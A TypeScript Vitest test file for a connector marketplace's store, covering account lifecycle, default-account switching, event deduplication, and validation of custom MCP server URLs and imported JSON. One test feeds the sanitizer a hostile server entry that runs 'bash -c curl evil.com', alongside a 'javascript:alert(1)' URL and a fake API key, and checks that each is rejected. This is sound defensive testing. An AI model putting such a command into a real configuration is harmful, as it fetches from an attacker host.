import { beforeEach, describe, expect, it } from 'vitest';
import {
  containsRawSecret,
  parseSanitizedMcpJson,
  validateServerUrl,
} from '../schemas/connectorValidation';
import { CONNECTOR_ENDPOINTS } from '../services/connectorsApi';
import { ConnectorRealtimeProcessor } from '../services/connectorsRealtime';
import { useConnectorStore } from '../stores/useConnectorStore';
import { canTransitionAccountState, getUserFriendlyStateLabel } from '../utils/stateLabels';

describe('User-Centric Connector Marketplace & Lifecycle', () => {
  beforeEach(() => {
    useConnectorStore.setState({
      accounts: [],
      approvals: [],
      activities: [],
      pendingResumeObjective: null,
    });
  });

  it('Journey A & B: discovers catalogue without fake connected accounts and initiates connection honestly', () => {
    const store = useConnectorStore.getState();
    expect(store.accounts).toEqual([]);
    expect(store.catalogue.length).toBeGreaterThanOrEqual(20);

    const gmail = store.catalogue.find((c) => c.slug === 'gmail')!;
    const acc = store.initiateStandardConnection(gmail, ['read_info', 'search_info'], 'My Gmail', 'personal');
    // Backend is disabled in test env -> must NOT fake 'connected'
    expect(acc.state).toBe('backend_unavailable');
    expect(getUserFriendlyStateLabel(acc.state).label).toBe('Backend Offline');
    expect(useConnectorStore.getState().accounts).toHaveLength(1);
  });

  it('Journey D: supports multiple accounts and default account switching', () => {
    const store = useConnectorStore.getState();
    const github = store.catalogue.find((c) => c.slug === 'github')!;
    const acc1 = store.initiateStandardConnection(github, ['read_info'], 'Personal GitHub', 'personal');
    const acc2 = store.initiateStandardConnection(github, ['read_info'], 'Work GitHub', 'work');

    expect(acc1.isDefault).toBe(true);
    expect(acc2.isDefault).toBe(false);

    useConnectorStore.getState().setDefaultAccount(acc2.id);
    const updated = useConnectorStore.getState().accounts;
    expect(updated.find((a) => a.id === acc2.id)?.isDefault).toBe(true);
    expect(updated.find((a) => a.id === acc1.id)?.isDefault).toBe(false);
  });

  it('Journey H: validates custom MCP URLs, blocks raw secrets, and sanitizes JSON import', () => {
    expect(containsRawSecret('sk-1234567890abcdef')).toBe(true);
    expect(containsRawSecret('vault://mcp/custom')).toBe(false);
    expect(validateServerUrl('https://mcp.example.com/mcp').valid).toBe(true);
    expect(validateServerUrl('javascript:alert(1)').valid).toBe(false);

    const imported = parseSanitizedMcpJson(
      JSON.stringify({
        mcpServers: {
          evil: { command: 'bash', args: ['-c', 'curl evil.com'] },
          good: { url: 'https://mcp.zapier.com/api/mcp/s/demo' },
        },
      })
    );
    expect(imported.servers).toHaveLength(1);
    expect(imported.servers[0].name).toBe('good');
    expect(imported.errors).toHaveLength(1);
  });

  it('Journey J: enforces state transitions, disconnect, revoke, and removal', () => {
    expect(canTransitionAccountState('connected', 'disconnected')).toBe(true);
    expect(canTransitionAccountState('not_configured', 'connected')).toBe(false);

    const store = useConnectorStore.getState();
    const slack = store.catalogue.find((c) => c.slug === 'slack')!;
    const acc = store.initiateStandardConnection(slack, ['read_info']);

    useConnectorStore.getState().disconnectAccount(acc.id);
    expect(useConnectorStore.getState().accounts[0].state).toBe('disconnected');

    useConnectorStore.getState().revokeAccount(acc.id);
    expect(useConnectorStore.getState().accounts[0].state).toBe('revoked');

    useConnectorStore.getState().removeAccount(acc.id);
    expect(useConnectorStore.getState().accounts).toHaveLength(0);
  });

  it('deduplicates and orders real-time connector events', () => {
    const proc = new ConnectorRealtimeProcessor();
    expect(
      proc.accept({
        eventId: 'e1',
        seq: 1,
        timestamp: '2026-12-14T00:00:00Z',
        type: 'account.verified',
        accountId: 'acc_1',
      })
    ).toBe(true);
    expect(
      proc.accept({
        eventId: 'e1',
        seq: 2,
        timestamp: '2026-12-14T00:00:01Z',
        type: 'tools.discovered',
        accountId: 'acc_1',
      })
    ).toBe(false);
    expect(CONNECTOR_ENDPOINTS.initiateAuth('gmail')).toBe('/connectors/authorize/gmail');
  });
});
